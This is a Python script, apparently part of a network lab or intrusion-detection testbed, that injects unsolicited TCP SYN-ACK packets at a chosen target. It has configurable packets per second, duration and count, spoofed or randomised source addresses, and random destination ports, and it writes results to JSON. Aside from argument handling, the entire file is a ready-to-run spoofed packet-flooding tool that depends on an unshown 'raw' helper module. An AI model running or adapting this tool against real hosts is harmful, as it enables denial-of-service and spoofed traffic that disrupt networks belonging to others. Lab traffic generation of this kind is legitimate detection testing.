#!/usr/bin/env python3
"""Unsolicited SYN-ACK injection: SYN-ACKs that answer no SYN."""
import argparse
import json
import random

import raw

HOSTS = ("10.0.0.1", "10.0.0.2", "10.0.0.66", "10.0.0.100")


def main():
    p = argparse.ArgumentParser(description=__doc__)
    p.add_argument("--target", default="10.0.0.1")
    p.add_argument("--spoof", default="10.0.0.100", help="none | random | fixed IP")
    p.add_argument("--src", default="10.0.0.66")
    p.add_argument("--sport", type=int, default=80)
    p.add_argument("--dport", type=int, default=0, help="0 = random ephemeral")
    p.add_argument("--pps", type=int, default=200)
    p.add_argument("--duration", type=float, default=10)
    p.add_argument("--count", type=int, default=0)
    p.add_argument("--json")
    a = p.parse_args()

    def make(i):
        src = a.src if a.spoof == "none" else (raw.random_ip(exclude=HOSTS) if a.spoof == "random" else a.spoof)
        dport = a.dport or random.randint(32768, 60999)
        return raw.tcp_packet(src, a.target, a.sport, dport, raw.SYN | raw.ACK,
                              ack=random.randint(0, 0xFFFFFFFF))

    res = raw.send_loop(make, a.target, a.pps, a.duration, a.count)
    res.update(attack="synack", target=a.target, spoof=a.spoof, pps=a.pps)
    if a.json:
        with open(a.json, "w") as f:
            json.dump(res, f)


if __name__ == "__main__":
    main()
